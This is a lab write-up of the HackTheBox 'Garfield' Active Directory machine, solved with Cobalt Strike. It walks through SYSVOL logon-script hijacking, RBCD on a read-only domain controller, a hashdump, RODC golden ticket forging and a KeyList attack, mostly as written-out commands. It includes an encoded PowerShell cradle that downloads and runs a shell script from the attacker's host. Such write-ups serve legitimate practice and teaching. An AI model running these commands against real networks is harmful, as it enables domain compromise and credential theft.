---
title: "Garfield HackTheBox with CobaltStrike C2" 
date: 2026-10-11 17:00:00 0000+
tags: [WriteUp, Garfield, HTB, Enumeration, Active Directory, BOF, spawnto, RODC, scriptPath, SYSVOL, Bloodhound, setuserpass BOF, AddMachineAccount, powerpick, Allowed RODC Password Replication Group, KeyList Attack, RODC Ticket Forging ,scshell ,Advanced Kerberos Ticket Forging, Privilege Escalation, bloodyAD, beacon, SilverTicket,cobaltstrike, RODC Administrators , C2, RODCNumber, RBCD, SMB, Rubeus, Windows]
categories: [WriteUps, HackTheBox]
image:
  path: /assets/images/Garfield_HTB/image_preview.png
---
# Garfield HackTheBox using CobaltStrike

Garfiled is an hard rated active directory box on hackthebox which focuses mainly on Active directory that **centers around a Read-Only Domain Controller (RODC) environment, SYSVOL script hijacking, and advanced Kerberos ticket forging.**

![image.png](/assets/images/Garfield_HTB/image.png)

## Exploitation

### Rustscan

We start off with the rustmap to find the open ports and services running on the box.

```bash
rustscan -a 10.129.244.207 -r 1-65535 -- -sC -sV -vv -oA nmap/garfield 10.129.244.207
```

![image.png](/assets/images/Garfield_HTB/image%201.png)

![image.png](/assets/images/Garfield_HTB/image%202.png)

Scan results show that there are numerous ports open on the box, since this is domain controller that we are scanning, these indicate that this is an active directory machine.

Also this is an assumed breach scenario meaning we have inital credentials at the start of box as `j.arbuckle:Th1sD4mnC4t!@1978` 

We also need to sync the DC time which is 1Day 8hrs 8mins 29 secs ahead of the actual time. This can be done by running ntpdate:

```bash
sudo ntpdate 10.129.244.207
```

The domain name is garfield.htb and the domain controller’s hostname is DC01. Adding these entries to /etc/hosts file.

### SMB Enumeration

Since we have valid credentials lets enumerate all the shares as the j.arbuckle user.

```bash
nxc smb garfield.htb -u 'j.arbuckle' -p 'Th1sD4mnC4t!@1978' --shares
```

![image.png](/assets/images/Garfield_HTB/image%203.png)

Nothing seems interesing here, lets check for the CVEs using the enum_cve module of NetExec.

```bash
nxc smb garfield.htb -u 'j.arbuckle' -p 'Th1sD4mnC4t!@1978' -M enum_cve
```

![image.png](/assets/images/Garfield_HTB/image%204.png)

*Note → At the time of box release the vulnerbility ResetNightmare was not identified, we’ll discuss at the end if this box is practically vulnerble to it or not.*

Nothing really interesting found with the SMB shares, lets gather bloodhound data and check if we have any outbounds from the owned objects.

### Bloodhound

Gathering bloodhound data using rusthound-ce.

```bash
rusthound-ce -d garfield.htb -u 'j.arbuckle' -p 'Th1sD4mnC4t!@1978' -f dc01.garfield.htb -i 10.129.244.207 -c All -z
```

![image.png](/assets/images/Garfield_HTB/image%205.png)

J.arbuckle had no outbounds as seen in bloodhound, but it is a part of IT SUPPORT group in the domain.

![image.png](/assets/images/Garfield_HTB/image%206.png)

Nothing really interesing found while enumerating other attributes such as kerberoastable users, asreproastable users, or shortest paths with unconstrained delegation.

One key insight obtained is this graph of l.wilson user.

![image.png](/assets/images/Garfield_HTB/image%207.png)

So we need to get to this user to be able to takeover the RODC01 machine, RODC is the READ ONLY DOMAIN CONTROLLER → This is used for the safety mechanisms in big organizations, we cannot create, change or delete objects in it, Only used for login and access the network resources without risking the security of the main network database.

### Shell as L.wilson (The Overlooked part)

So we dont have anything from the J.arbuckle as per bloodhound, using bloodyAD to read more minute details from J.arbuckle. See if this user has write access to any of the other attributes of the user.

```bash
bloodyad -u 'j.arbuckle' -p 'Th1sD4mnC4t!@1978' --dc-ip 10.129.244.207 -d garfield.htb get writable --detail
```

![image.png](/assets/images/Garfield_HTB/image%208.png)

We saw that it has write access over the `scriptPath` attribute of L.wilson account.

The `scriptpath` is where the scripts are stored in domain, which is in the `SYSVOL` directory, but earlier we saw that we only have READ access to it, Netexec doesnt really show us that part.

So lets take a look at it.

```bash
smbclient //dc01.garfield.htb/SYSVOL -U 'j.arbuckle'%'Th1sD4mnC4t!@1978'
```

![image.png](/assets/images/Garfield_HTB/image%209.png)

We saw a .bat file present inside scripts directory, this file is maybe writable by us, if we can write to it and this script is running as l.wilson, we can get a shell as her.

![image.png](/assets/images/Garfield_HTB/image%2010.png)

Its just a normal printer script doing its job.

Ill use powershell cradle to do this, for this we have shell.ps1 in our working directory and cradle.txt.

![image.png](/assets/images/Garfield_HTB/image%2011.png)

```bash
@echo off
powershell -enc "SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAC4ARABvAHcAbgBsAG8AYQBkAFMAdAByAGkAbgBnACgAJwBoAHQAdABwADoALwAvADEAMAAuADEAMAAuADEANAAuADkAMQA6ADkAOQA5ADkALwBzAGgAZQBsAGwALgBwAHMAMQAnACkA"
```

Now lets update the l.wilson’s scriptPath since we have writeaccess.

```bash
bloodyad -u 'j.arbuckle' -p 'Th1sD4mnC4t!@1978' --dc-ip 10.129.244.207 -d garfield.htb set object l.wilson scriptpath -v printerDetect.bat
```

![image.png](/assets/images/Garfield_HTB/image%2012.png)

After 5 seconds we have a hit on our python server for the shell.ps1 and a shell on port 9001 as l.wilson.

![image.png](/assets/images/Garfield_HTB/image%2013.png)

Now we have a working shell as L.wilson.

Since we are doing this using the C2, Ill fire up CobaltStrike and add a beacon payload as l.wilson user and execute with the shell access to get a beacon.

## CobaltStrike C2

### Setting up the listeners in C2

Setting listeners up, so that we can recieve connections back to us.

![image.png](/assets/images/Garfield_HTB/image%2014.png)

Now we generate the windows stageless payloads and save them.

### Initial Beacon as L.wilson

Now we upload our beacon_httpx64.exe file to the shell we obtained and execute it.

![image.png](/assets/images/Garfield_HTB/image%2015.png)

Executing the payload, we have a CS beacon running on our C2 client.

![image.png](/assets/images/Garfield_HTB/image%2016.png)

Now what I saw here is that the DC has an internal IP address of 192.168.100.1, upon enumeration we discovered another RODC, read only domain controller in the domain with IP 192.168.100.2

```bash
powershell ipconfig /displaydns
```

![image.png](/assets/images/Garfield_HTB/image%2017.png)

So earlier with bloodhound, we can change the password for l.wilson_adm account in the domain.

Setting the spawnto_x64 to svchost.exe using ak-settings.

```bash
ak-settings spawnto_x64 "c:\Windows\System32\svchost.exe"
```

![image.png](/assets/images/Garfield_HTB/image%2018.png)

### Authentication as L.wilson_adm

Changing the password of L.wilson_adm user using the setuserpass BOF.

```bash
setuserpass L.wilson_adm aashwin10! GARFIELD.HTB
```

![image.png](/assets/images/Garfield_HTB/image%2019.png)

Now lets create a token using make_token BOF.

![image.png](/assets/images/Garfield_HTB/image%2020.png)

### RBCD (Resource Based Constrained Delegation) on RODC01

From bloodhound we have WRITE access to the RODC, configuring RBCD will let us compromise the RODC machine in domain.

Ill import Powerview in C2, to configure it.

```bash
powershell-import /opt/crtptools/PowerView.ps1
powershell Get-DomainComputer -Server 'dc01' | Get-DomainObjectAcl -Server 'dc01' | ? { $_.ActiveDirectoryRights -eq 'WriteProperty' } | select ObjectDN,SecurityIdentifier
```

![image.png](/assets/images/Garfield_HTB/image%2021.png)

ObjectSID `S-1-5-21-2502726253-3859040611-225969357-3107` is the `L.WILSON_ADM’s` representing that this user can configure RBCD.

One more requirement is that we need a account which has an SPN set, and that we control that account.

So lets check the Machine Account Quota for `L.wilson_adm` account.

![image.png](/assets/images/Garfield_HTB/image%2022.png)

This means we can add upto 10 machines in the domain.

Using the AddMachineAccount BOF to add a computer to the domain.

```bash
AddMachineAccount EvilComputer aashwin10!
```

![image.png](/assets/images/Garfield_HTB/image%2023.png)

Now we check the properties of the RODC01 account.

```bash
powerpick get-adcomputer RODC01 -properties principalsallowedtodelegatetoaccount
```

![image.png](/assets/images/Garfield_HTB/image%2024.png)

Configuring RBCD.

```bash
powerpick Set-ADComputer RODC01$ -PrincipalsAllowedToDelegateToAccount EvilComputer$
```

![image.png](/assets/images/Garfield_HTB/image%2025.png)

We have successfully configured it. Now we request a tgt for our evilcomputer machine account.

```bash
execute-assembly /opt/SharpCollection/NetFramework_4.7_Any/Rubeus.exe hash /password:aashwin10! /user:evilcomputer$ /domain:garfield.htb
```

![image.png](/assets/images/Garfield_HTB/image%2026.png)

Now we use this AES256 key to get TGT.

```bash
execute-assembly /opt/SharpCollection/NetFramework_4.7_Any/Rubeus.exe asktgt /aes256:5E686DF36FCC46A836DC990D015A954EB9264C62E530EEBF8DAF020F8A5ABFE6 /user:evilcomputer$ /nowrap
```

![image.png](/assets/images/Garfield_HTB/image%2027.png)

Now we use this ticket to request an S4U for RODC01.

```bash
execute-assembly /opt/SharpCollection/NetFramework_4.7_Any/Rubeus.exe s4u /nowrap /impersonateuser:Administrator /msdsspn:CIFS/RODC01.GARFIELD.HTB /domain:GARFIELD.HTB /user:EvilComputer$ /ticket:<tgt of evilcomputer$>
```

![image.png](/assets/images/Garfield_HTB/image%2028.png)

Saving this ticket to a file and then creating a fake Administrator token.

*NOTE - ALWAYS CREATE AN ADMINISTRATOR TOKEN USING THE DOMAIN NAME, OTHERWISE THE LISTING ON REMOTE MACHINE OR JUMPING ON REMOTE MACHINE WILL NOT WORK.*

### SYSTEM on RODC01

```bash
make_token GARFIELD\Administrator fakepass
kerberos_ticket_use /home/a45hw1n/HTB/machines/garfield/ticket.kirbi
ls \\RODC01.GARFIELD.HTB\C$
```

![image.png](/assets/images/Garfield_HTB/image%2029.png)

Using SCSHELL to jump to RODC01.

```bash
jump scshell64 RODC01.GARFIELD.HTB smb
```

Now we have a SYSTEM’s beacon running on RODC01.

![image.png](/assets/images/Garfield_HTB/image%2030.png)

Doing a hashdump here, reveal some juicy hashes for us.

```bash
hashdump
```

![image.png](/assets/images/Garfield_HTB/image%2031.png)

One key thing to observe in this hashdump is that the krbtgt_8245 is the unique object here with distinct hash. Other accounts have same hashes which translates to `aashwin10!` password which we set for L.wilson_adm and the EvilComputer$ we created.

### RODC Golden Ticket

Maybe we can use KRBTGT_8245 to create golden tickets and get to DC01.

Now when there is READ ONLY DOMAIN CONTROLLER is involved while forging tickets in this case. Check this out

[https://www.thehacker.recipes/ad/movement/kerberos/forged-tickets/rodc-golden-tickets](https://www.thehacker.recipes/ad/movement/kerberos/forged-tickets/rodc-golden-tickets)

Using the above blog as a reference to create golden tickets.

For this attack to work we need to add the Administrator account to the “Allowed RODC Password Replication Group”.

![image.png](/assets/images/Garfield_HTB/image%2032.png)

Since Administrator is currently the part of “Denied RODC Password Replication Group”.

L.wilson_adm has AddSelf privileges over to RODC Administrator group.

![image.png](/assets/images/Garfield_HTB/image%2033.png)

Lets add him to `RODC administrators` first and then we should be able to add `Administrator` to the `Allowed RODC Password Replication Group`

```bash
powershell Add-DomainGroupMember -Identity "RODC Administrators" -Members "L.wilson_adm"
powershell get-netgroupmember "RODC administrators"
```

![image.png](/assets/images/Garfield_HTB/image%2034.png)

Now lets add ourselves to the `Allowed RODC Password Replication Group`

```bash
powershell Set-DomainObject -Identity RODC01.GARFIELD.HTB -Set @{'msDS-RevealOnDemandGroup'=@('CN=ALLOWED RODC PASSWORD REPLICATION GROUP,CN=USERS,DC=GARFIELD,DC=HTB', 'CN=ADMINISTRATOR,CN=USERS,DC=GARFIELD,DC=HTB')}
```

![image.png](/assets/images/Garfield_HTB/image%2035.png)

Earlier the Administrator account was absent from the msds-RevealOnDemandGroup. Now it is added.

And we optionally also cleared the msds-NeverRevealGroup.

```bash
Set-ADObject -Identity "CN=RODC01,OU=Domain Controllers,DC=garfield,DC=htb" -Clear "msDS-NeverRevealGroup"
```

We also need the AES256 key of the krbtgt_8245 account, for that we’ll use mimikatz.

```bash
mimikatz lsadump::lsa /inject /user:krbtgt_8245
```

![image.png](/assets/images/Garfield_HTB/image%2036.png)

Now we forge a golden ticket.

```bash
execute-assembly /opt/SharpCollection/NetFramework_4.7_Any/Rubeus.exe golden /rodcNumber:8245 /flags:forwardable,renewable,enc_pa_rep /nowrap /outfile:goldenticket.kirbi /aes256:d6c93cbe006372adb8403630f9e86594f52c8105a52f9b21fef62e9c7a75e240 /user:Administrator /id:500 /domain:GARFIELD.HTB /sid:S-1-5-21-2502726253-3859040611-225969357
```

![image.png](/assets/images/Garfield_HTB/image%2037.png)

Now using this ticket.kirbi, we get a TGS.

```bash
execute-assembly /opt/SharpCollection/NetFramework_4.7_Any/Rubeus.exe asktgs /enctype:aes256 /keyList /ticket:<goldent b64 ticket here> /service:krbtgt/garfield.htb
```

![image.png](/assets/images/Garfield_HTB/image%2038.png)

Now we have the password hash for the Administrator account.

### SYSTEM on DC01

Now I got on the RODC beacon and requested TGS again, this time with `/ptt` to insert it into memory.

```bash
execute-assembly /opt/SharpCollection/NetFramework_4.7_Any/Rubeus.exe asktgs /enctype:aes256 /keyList /ticket:<b64 golden ticket> /service:krbtgt/garfield.htb /nowrap /ptt /dc:dc01.garfield.htb
```

![image.png](/assets/images/Garfield_HTB/image%2039.png)

Now since the ticket is injected in the memory we can list the administrator desktop on the DC.

```bash
ls \\dc01.garfield.htb\c$\users\administrator\desktop\
```

![image.png](/assets/images/Garfield_HTB/image%2040.png)

And we can use SCSHELL64 to jump to DC01.

```bash
jump scshell64 dc01.garfield.htb smb
```

![image.png](/assets/images/Garfield_HTB/image%2041.png)

Lets cat out both the user and root flags.

![image.png](/assets/images/Garfield_HTB/image%2042.png)

Rooted!

![image.png](/assets/images/Garfield_HTB/image%2043.png)